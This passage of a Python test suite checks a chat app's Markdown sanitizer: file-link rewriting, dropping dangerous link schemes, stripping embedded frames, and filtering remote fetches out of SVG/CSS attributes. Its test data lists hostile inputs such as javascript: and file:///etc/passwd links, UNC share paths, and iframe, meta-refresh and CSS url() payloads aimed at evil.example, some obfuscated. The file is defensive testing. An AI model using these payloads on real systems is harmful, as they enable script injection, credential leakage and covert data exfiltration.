        assert "break-words" in line and re.search(r"min-w-0|max-w-full|max-w-\[95%\]", line), line


# -- links in Markdown: every renderer of the wrapper ------------------------------------------

RENDERERS = [("chat", False), ("chat", True), ("preview", None), ("markdown", None)]
RENDERER_IDS = ["bot", "user", "code viewer preview", "model card"]


def _render_links(destinations):
    """The href of the one link each destination renders to, in every renderer of the wrapper
    (None when the link has no href at all)."""
    ops = []
    for op, dark in RENDERERS:
        for dest in destinations:
            md = f"[f]({dest})"
            ops.append([op, md, dark] if op == "chat" else [op, md])
    outs = iter(_run(ops))
    result = {}
    for name in RENDERER_IDS:
        for dest in destinations:
            html = next(outs)
            anchors = _anchors(html)
            assert len(anchors) == 1, (name, dest, html)
            href = re.search(r'href="([^"]*)"', anchors[0])
            result[(name, dest)] = (href.group(1).replace("&amp;", "&") if href else None, html)
    return result


FILE_LINKS = [
    ("sandbox:/home/user/Documents/out.csv", "/api/file?path=%2Fhome%2Fuser%2FDocuments%2Fout.csv"),
    ("C:\\Users\\a\\out.csv", "/api/file?path=C%3A%5CUsers%5Ca%5Cout.csv"),
    ("C:/Users/a/out.csv", "/api/file?path=C%3A%2FUsers%2Fa%2Fout.csv"),
    ("sandbox:/C:/Users/a/out.csv", "/api/file?path=C%3A%2FUsers%2Fa%2Fout.csv"),
    ("/home/user/B\u00fccher/out.csv", "/api/file?path=%2Fhome%2Fuser%2FB%C3%BCcher%2Fout.csv"),
    ("</home/user/My Files/out.csv>", "/api/file?path=%2Fhome%2Fuser%2FMy%20Files%2Fout.csv"),
    ("/home/user/report.pdf#page=2", "/api/file?path=%2Fhome%2Fuser%2Freport.pdf#page=2"),
    ("sandbox:/home/user/r.pdf#page=3", "/api/file?path=%2Fhome%2Fuser%2Fr.pdf#page=3"),
    ("/home/user/C%23.md", "/api/file?path=%2Fhome%2Fuser%2FC%23.md"),
]


def test_a_file_link_goes_to_the_file_lane():
    got = _render_links([dest for dest, _ in FILE_LINKS])
    for name in RENDERER_IDS:
        for dest, want in FILE_LINKS:
            href, html = got[(name, dest)]
            assert href == want, f"{name}: {dest}: {html}"


DANGEROUS_LINKS = [
    "javascript:alert(1)", "JAVASCRIPT:alert(1)", "jav&#x09;ascript:alert(1)", "data:text/html,x",
    "vbscript:msgbox(1)", "file:///etc/passwd", "blob:http://localhost:3000/a", "SANDBOX:/x",
    "sandbox:javascript:alert(1)",
]


def test_dangerous_link_schemes_stay_empty():
    got = _render_links(DANGEROUS_LINKS)
    for name in RENDERER_IDS:
        for dest in DANGEROUS_LINKS:
            href, html = got[(name, dest)]
            assert not href, f"{name}: {dest} kept a target: {html}"
            attrs = " ".join(re.findall(r'="([^"]*)"', html)).lower()
            for scheme in ("javascript", "vbscript", "data:", "file:", "blob:", "sandbox"):
                assert scheme not in attrs, f"{name}: {dest}: {html}"


SAFE_LINKS = ["https://x.example/a", "mailto:a@b.c", "#section", "relative/a.csv", "//host.example/x"]


def test_safe_links_are_unchanged():
    got = _render_links(SAFE_LINKS)
    for name in RENDERER_IDS:
        for dest in SAFE_LINKS:
            href, html = got[(name, dest)]
            assert href == dest, f"{name}: {dest}: {html}"


def test_an_own_file_link_is_not_wrapped_twice():
    dest = "/api/file?path=%2Fhome%2Fa.csv"
    got = _render_links([dest])
    for name in RENDERER_IDS:
        href, html = got[(name, dest)]
        assert href == dest, f"{name}: {html}"


def test_a_windows_or_encoded_picture_path_loads_from_the_file_lane():
    """Both Markdown libraries percent-encode a destination, so the decision sees `C:%5C...`;
    the picture still loads its own file, in the wrapper and in the document renderer."""
    md = "![c](C:\\Users\\a\\c.png)\n\n![d](/home/user/B\u00fccher/d.png)"
    chat, doc = _run([["chat", md, False], ["doc", md]])
    for name, html in (("chat", chat), ("document", doc)):
        srcs = re.findall(r'<img\b[^>]*src="([^"]*)"', html)
        assert srcs == ["/api/file?path=C%3A%5CUsers%5Ca%5Cc.png",
                        "/api/file?path=%2Fhome%2Fuser%2FB%C3%BCcher%2Fd.png"], (name, html)


# -- round 1: share paths, raw embeds, the copies, the wording ------------------------------

UNC_OWN = [
    "/api/file?path=%5C%5Cevil.example%5Cs%5Cx.png",
    "/api/file?path=//evil.example/share/x.png",
    "/api/file?path=%5C%5C%3F%5CUNC%5Cevil.example%5Cs%5Cx.png",
    "/api/file?path=%5C%5C.%5Cpipe%5Cx",
    "/api/file?path=%5C%3F%3F%5CUNC%5Cevil.example%5Cs",
    "/api/file?path=%20%5C%5Cevil.example%5Cs%5Cx.png",
    "/api/file?path=a.png&path=%5C%5Cevil.example%5Cs%5Cx.png",
    "sandbox:\\\\evil.example\\s\\x.png",
]


def test_a_share_path_is_never_an_own_picture():
    """On Windows the server opening `\\\\host\\share` is an SMB connection to that host."""
    outs = _run([["own", s] for s in UNC_OWN] + [["chat", f"![p]({UNC_OWN[0]})", False],
                                                  ["own", "/api/file?path=C%3A%5Cx.png"]])
    for s, value in zip(UNC_OWN, outs):
        assert value is None, (s, value)
    assert "<img" not in outs[len(UNC_OWN)], outs[len(UNC_OWN)]
    assert outs[-1] == "/api/file?path=C%3A%5Cx.png"


RAW_EMBEDS = [
    '<iframe src="http://evil.example/f"></iframe>',
    '<IFRAME/src=http://evil.example/f>',
    '<ifr<iframe>ame src="http://evil.example/f">',
    '<object data="http://evil.example/o"></object>',
    '<embed src="http://evil.example/e">',
    '<portal src="http://evil.example/p"></portal>',
    '<frameset><frame src="http://evil.example/fr"></frameset>',
    '<link rel="stylesheet" href="http://evil.example/c.css">',
    '<meta http-equiv="refresh" content="0;url=http://evil.example/m">',
    '<base href="http://evil.example/">',
    '<p>text <span>inline</span> <iframe src="http://evil.example/i"></iframe> after</p>',
]


def test_raw_frames_and_head_elements_never_reach_a_markdown_frame():
    md = "\n\n".join(RAW_EMBEDS) + "\n\n<img src=\"https://evil.example/kept-for-the-policy.png\">\n"
    stripped = _run([["strip", s] for s in RAW_EMBEDS])
    for raw, out in zip(RAW_EMBEDS, stripped):
        assert "evil.example" not in out or "<" not in out.split("evil.example")[0][-40:], (raw, out)
        assert not re.search(r"<\s*/?\s*(iframe|frame|object|embed|portal|link|meta|base)\b", out, re.I), (raw, out)
    doc, editor = _run([["doc", md], ["editor", md]])
    for name, html in (("document", doc), ("editor", editor)):
        assert not re.search(r"<\s*/?\s*(iframe|frame|frameset|object|embed|portal|link|meta|base)\b", html, re.I), (name, html)
        # The raw picture stays; the frame policy blocks it (and the editor saves it as it is).
        assert "kept-for-the-policy.png" in html, (name, html)
        assert "<span>inline</span>" in html and "after" in html, (name, html)


def test_the_editor_saves_the_same_markdown_without_the_embeds():
    """The editor may drop the embeds from what it shows because the save's conversion back to
    Markdown (markdownify behind /api/file/save) drops them anyway: same file either way. Only an
    iframe left unclosed differs, and there the strip keeps MORE: unstripped, the browser reads
    everything after it as the frame's fallback text, and the save lost it."""
    markdownify = pytest.importorskip("markdownify").markdownify
    closed = [e for e in RAW_EMBEDS if not e.startswith(("<IFRAME/", "<ifr<"))]
    md = ("# Notes\n\n![chart](https://evil.example/c.png)\n\n" + "\n\n".join(closed)
          + "\n\n| a | b |\n|---|---|\n| 1 | 2 |\n")
    editor, glob = _run([["editor", md], ["global", md]])
    assert editor != glob

    def saved(html):
        return re.sub(r"\n{3,}", "\n\n", markdownify(html, heading_style="ATX")).strip() + "\n"

    # Where an inline frame sat between two spaces, the unstripped save keeps both; Markdown
    # renders a run of spaces as one, so the file reads the same.
    def spaces(text):
        return re.sub(r"[ \t]+", " ", text)

    assert spaces(saved(editor)) == spaces(saved(glob))
    assert "![chart](https://evil.example/c.png)" in saved(editor)


def test_an_entity_in_alt_text_is_escaped_once():
    doc, = _run([["doc", "![a &amp; b <i>](https://r.example/i.png) ![c &amp; d](/api/file?path=c.png)"]])
    assert "</svg>a</span> &amp; b &lt;i&gt;</a>" in doc and "&amp;amp;" not in doc, doc
    assert 'alt="c &amp; d"' in doc, doc


def test_a_markdown_file_holding_an_html_document_stays_markdown():
    page = "<!DOCTYPE html><html><body><img src=\"https://evil.example/x.png\"></body></html>"
    md_doc, markdown_doc, html_doc, txt_doc = _run([
        ["isHtml", {"name": "report.md", "content": page}],
        ["isHtml", {"name": "Report.MARKDOWN", "content": page}],
        ["isHtml", {"name": "page.html", "content": "x"}],
        ["isHtml", {"name": "notes.txt", "content": page}],
    ])
    assert (md_doc, markdown_doc, html_doc, txt_doc) == (False, False, True, True)
    # The viewer chooses the HTML frame through this one helper.
    viewer = _source(DOC_VIEWER)
    assert viewer.count("const htmlContent = isHtmlDocument(doc) ? extractHtmlContent(doc.content ?? '') : null;") == 1
    assert viewer.count("extractHtmlContent(") == 3  # the definition, isHtmlDocument, the viewer


DROP = None
KEEP_CASES = [
    # A src keeps the file lane's own address, never the raw value.
    (("img", "src", "/api/file?path=c.png"), "/api/file?path=c.png"),
    (("img", "src", "sandbox:/out/c.png"), "/api/file?path=%2Fout%2Fc.png"),
    (("img", "src", "/api/config"), "/api/file?path=%2Fapi%2Fconfig"),
    (("img", "src", "https://evil.example/x.png"), DROP),
    (("img", "src", "/api/file?path=%5C%5Cevil%5Cs"), DROP),
    # An inline picture fetches nothing and stays in the PDF; only on an img.
    (("img", "src", "data:image/png;base64,iVBORw0KGgo="), "data:image/png;base64,iVBORw0KGgo="),
    (("iframe", "src", "data:text/html,<p>x</p>"), DROP),
    (("img", "srcset", "/api/file?path=c.png 1x"), DROP),
    (("video", "poster", "/api/file?path=c.png"), DROP),
    (("td", "background", "https://evil.example/b.png"), DROP),
    (("source", "src", "https://evil.example/v.mp4"), DROP),
    (("image", "href", "https://evil.example/s.png"), DROP),
    (("use", "xlink:href", "https://evil.example/s.svg#a"), DROP),
    (("use", "href", "#shape"), "#shape"),
    (("a", "href", "https://example.org/doc"), "https://example.org/doc"),
    # SVG presentation attributes are CSS: a url() fetches unless it points inside the document.
    (("rect", "mask", "url(http://evil.example/c1.svg#m)"), DROP),
    (("rect", "clip-path", "url( 'http://evil.example/c2.svg#c' )"), DROP),
    (("rect", "fill", "url(http://evil.example/c4.svg#g) red"), DROP),
    (("path", "marker-end", "url(http://evil.example/m.svg#a)"), DROP),
    (("rect", "filter", "url(#blur) url(http://evil.example/f.svg#x)"), DROP),
    (("svg", "cursor", "url(http://evil.example/c.cur), auto"), DROP),
    (("rect", "fill", "u\\72l(http://evil.example/c.svg#g)"), DROP),
    (("rect", "mask", "url(#local-mask)"), "url(#local-mask)"),
    (("rect", "fill", "url( \"#grad\" )"), "url( \"#grad\" )"),
    (("rect", "fill", "#ff0000"), "#ff0000"),
    (("span", "style", "background-color: #ff0"), "background-color: #ff0"),
    (("span", "style", "background: URL(https://evil.example/b.png)"), DROP),
    (("span", "style", "background: u\\72l(https://evil.example/b.png)"), DROP),
    (("div", "style", "background-image: image-set('x.png' 1x)"), DROP),
    (("p", "align", "center"), "center"),
    (("span", "title", "C:\\Users\\a"), "C:\\Users\\a"),
]


def test_a_markdown_files_pdf_copy_keeps_only_own_sources():
    outs = _run([["keep", list(args)] for args, _ in KEEP_CASES])
    for (args, want), got in zip(KEEP_CASES, outs):
        assert got == want, (args, got)
    sanitize = _source(SANITIZE)
    assert "DOMPurify.addHook('uponSanitizeAttribute', keepOwnSource);" in sanitize
    assert "DOMPurify.removeHook('uponSanitizeAttribute', keepOwnSource);" in sanitize
    hook = _slice(SANITIZE, "function keepOwnSource(", "\n}\n")
    # The kept value is written back, so the canonical address is what the copy fetches.
    assert "if (kept === null) event.keepAttr = false;" in hook and "else event.attrValue = kept;" in hook
    own = sanitize.split("const OWN_SOURCES_COPY", 1)[1].split("};", 1)[0]
    for tag in ("'iframe'", "'object'", "'embed'", "'link'", "'meta'", "'base'"):
        assert tag in own, tag
    editor = _source(DOC_EDITOR)
    assert ("contentDiv.innerHTML = sanitizeDocumentCopy(body.innerHTML, "
            "{ ownSourcesOnly: isMarkdownPath(filePath) });") in editor


def test_the_picture_link_explains_itself_in_every_language():
    texts = {}
    for locale in LOCALES:
        catalogue = json.loads((WEB / "messages" / f"{locale}.json").read_bytes().decode("utf-8"))
        texts[locale] = catalogue["common"]["markdownPictureLink"]
        assert texts[locale].strip() and "\u2014" not in texts[locale], locale
    assert texts["de"] == "Bild auf einem anderen Server. Öffnet sich in einem neuen Tab."
    assert len(set(texts.values())) == len(LOCALES), "an untranslated copy"
    _, html = _run([["locale", "de"], ["chat", f"![p]({SECRET})", False]])
    assert f'<span class="sr-only"> {texts["de"]}</span>' in html, html
    assert re.search(r'<span title="' + re.escape(texts["de"]) + "\n", html), html


def test_the_model_card_links_look_like_links_and_long_addresses_wrap():
    long = "https://images.example.com/" + "a" * 120 + ".png"
    card, chat = _run([["markdown", f"[docs](https://docs.example)\n\n![]({long})"],
                       ["chat", f"![]({long})", False]])
    for a in _anchors(card):
        assert 'class="underline break-all"' in a, a
    for html in (card, chat):
        assert re.search(r'<span title="[^"]*" class="\[overflow-wrap:anywhere\]">', html), html


def test_the_icon_never_ends_a_line_alone():
    outs = _run([["chat", "![Quarterly diagram](https://a.example/q.png)", False],
                 ["chat", "![กิน x](https://a.example/t.png)", False]])
    first = re.search(r'<span class="whitespace-nowrap"><svg data-icon="Image" aria-hidden="true"></svg>([^<]*)</span>([^<]*)<span class="sr-only">', outs[0])
    assert first and first.groups() == ("Q", "uarterly diagram"), outs[0]
    # A combining mark stays with its letter (one grapheme), Thai here.
    thai = re.search(r'<span class="whitespace-nowrap"><svg[^>]*></svg>([^<]*)</span>', outs[1])
    assert thai and thai.group(1) == "กิ", outs[1]


def test_the_document_viewers_icon_stays_with_its_label():
    """Kept on one line with the label's first character, as in the chat; a leading character
    reference is one unit, so it is never cut into `&` and `amp;`."""
    plain, entity, thai = _run([["doc", "![Figure A](https://f.example/a.png)"],
                                ["doc", "![&amp; more](https://f.example/b.png)"],
                                ["doc", "![\u0e01\u0e34\u0e19](https://f.example/c.png)"]])
    nowrap = r'<span style="white-space:nowrap"><svg\b[^>]*>.*?</svg>([^<]*)</span>([^<]*)</a>'
    assert re.search(nowrap, plain).groups() == ("F", "igure A"), plain
    assert re.search(nowrap, entity).groups() == ("&amp;", " more"), entity
    assert re.search(nowrap, thai).group(1) == "\u0e01\u0e34", thai
